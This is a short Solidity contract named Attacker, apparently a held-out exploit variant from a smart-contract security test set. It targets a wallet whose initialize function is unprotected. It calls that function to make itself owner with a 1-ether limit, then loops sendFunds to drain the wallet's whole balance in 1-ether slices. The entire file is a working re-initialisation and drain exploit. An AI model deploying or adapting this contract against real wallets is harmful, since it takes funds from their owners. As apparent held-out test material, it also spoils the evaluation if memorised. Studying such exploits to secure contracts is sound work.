// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IWallet {
    function initialize(address newOwner, uint256 newLimit) external;
    function sendFunds(address payable to, uint256 amount) external;
}

/// Held-out variant: re-initialise with a small limit and drain in slices.
contract Attacker {
    IWallet immutable wallet;

    constructor(address t) payable { wallet = IWallet(t); }

    function attack() external {
        wallet.initialize(address(this), 1 ether);
        while (address(wallet).balance >= 1 ether) {
            wallet.sendFunds(payable(address(this)), 1 ether);
        }
    }

    receive() external payable {}
}
